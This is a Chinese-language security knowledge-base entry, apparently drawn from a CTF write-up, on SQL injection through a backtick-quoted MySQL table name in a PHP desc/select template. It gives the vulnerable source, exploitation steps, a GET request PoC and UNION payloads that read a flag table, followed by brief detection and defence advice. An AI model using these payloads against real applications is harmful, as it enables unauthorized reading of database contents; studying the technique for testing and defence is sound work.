---
id: web-generic-sqli-desc-backtick-identifier-union-injection
title: desc `secret_{$table}` 反引号标识符注入：table 传 test` ` where 1=2 union select ...，用空格标识符当别名让第二条 SELECT 的 UNION 读 flag
type: scenario
domain: web
path: web/generic/sqli
technique: desc-backtick-identifier-union-injection
tags:
- sqli
- mysql
- desc
- backtick
- identifier
- union
- injection
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1286
  verified_at: '2026-12-15T04:56:40+08:00'
  notes: 已对照原文与图12-14核对：源码 desc `secret_{$table}` 与 select 'flag{xxx}' from secret_{$table}、payload test` ` where 1=2 union select ...、以空格标识符作别名/desc 第二参数及最终 URL 均与原文一致。未本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-desc-backtick-identifier-union-injection/
draft: false
kb_aliases:
- desc 注入
- DESCRIBE 反引号 注入
- 反引号 空格 标识符 注入
- secret_ 表名 注入
- mysqldesc 注入 union select
- desc 后的注入
---

## 一句话结论

后端用 `desc `secret_{$table}`` 与 `select 'flag{xxx}' from secret_{$table}` 把表名直接塞进反引号里时，传 `table=test` ` where 1=2 union select flagUwillNeverKnow from secret_flag`：第一个反引号闭合 `secret_test`，`` ` ` ``（反引号包一个空格）在 MySQL 里是合法标识符（当表别名），后面的 `where 1=2 union select <列> from secret_flag` 进入第二条 SELECT，使原查询部分无结果、UNION 行返回 flag 列（`desc` 支持 tbl_name [col_name|wild] 两个参数，第一条 desc 语句不报错）。

## 原理

- **源码模板**（原文）：
  ```php
  $table = Filter($_GET['table']);
  mysqli_query($mysqli,"desc `secret_{$table}`") or Hacker();
  $sql = "select 'flag{xxx}' from secret_{$table}";
  $ret = sql_query($sql); echo $ret[0];
  ```
  表名前后被反引号包住，但输入里的反引号未被过滤。
- **反引号逃逸**：MySQL 的 `` ` `` 是标识符引用符。payload `test` ` where 1=2 union select ...` 让拼接结果变成 `secret_test` + ` ` + `` ` where 1=2 union select ...` `` 的前导一段；连续两个反引号（中间带空格）被 MySQL 当作一个“空格标识符”，可用作表别名，于是 `` from secret_test` ` `` 成立的表名部分被解掉，`where 1=2 union select ...` 成为 SELECT 的子句。
- **两条语句**：
  - 第一条 `desc `secret_test` ` where 1=2 union select 1`` —— DESC 支持 `tbl_name [col_name | wild]` 语法，第二参数为通配列名，不报错（原文：在 MySQL 里反引号是保留字符、连续两反引号相当于空格）；该句不产生我们要的数据。
  - 第二条 `select 'flag{xxx}' from secret_test` ` where 1=2 union select flagUwillNeverKnow from secret_flag` —— `where 1=2` 让原查询部分失效，`union select` 从 `secret_flag` 取 flag 列回显。
- **注意**：原文说句二需要“查询的第一部分失效”（where 1=2），所以 union 结果的列名/顺序要与原列一致（用 `select 1` 先测列数）。

## 触发条件

- 输入拼进反引号包裹的标识符（如 `` `secret_{$table}` ``），反引号未被过滤。
- 后端有 `desc`/`select ... from` 两条语句且最后一条结果会输出（`$ret[0]`）。
- 可做 UNION 注入（列数匹配、可回显）。

## 利用步骤

1. 找源码/备份文件泄露（原文 `index.php~`）确认模板 `desc `secret_{$table}`` 与 `select 'flag{xxx}' from secret_{$table}`。
2. 先测列数：`table=test` ` where 1=2 union select 1`（或按报错调列数）。
3. 查列名：`desc secret_flag` 或用 union 读 `information_schema.columns`。
4. 读 flag：`table=test` ` where 1=2 union select flagUwillNeverKnow from secret_flag`。

## PoC

```http
GET /index.php?table=test`%20`%20where%201=2%20union%20select%20flagUwillNeverKnow%20from%20secret_flag HTTP/1.1
```

```sql
desc `secret_test` ` where 1=2 union select 1`
select 'flag{xxx}' from secret_test` ` where 1=2 union select flagUwillNeverKnow from secret_flag
```

## 变体与关联

- **变体**：反引号逃逸也可用于其他 `` `{input}` `` 模板（如 `` select * from `db`.`$t` ``）；无 union 回显时可转布尔/时间盲注。
- **关联**：[[web-generic-sqli-mysql-union-syntax-mutation-bypass]]（MySQL UNION 注入语法变形合集）、[[web-generic-sqli-order-by-escsql-identifier-context-mismatch]]（标识符位置注入）。
- **边界**：`Filter()` 过滤/转义反引号、使用预处理或表名白名单时失效。

## 检测与防御

- 表名/列名用白名单映射，不接受拼接；标识符位置也无法参数化时务必枚举校验。
- 检测：table 等参数含反引号、`union`、`where`、`select` 等关键字。
- 关闭详细报错；部署时禁止 `.php~` 备份文件被访问。
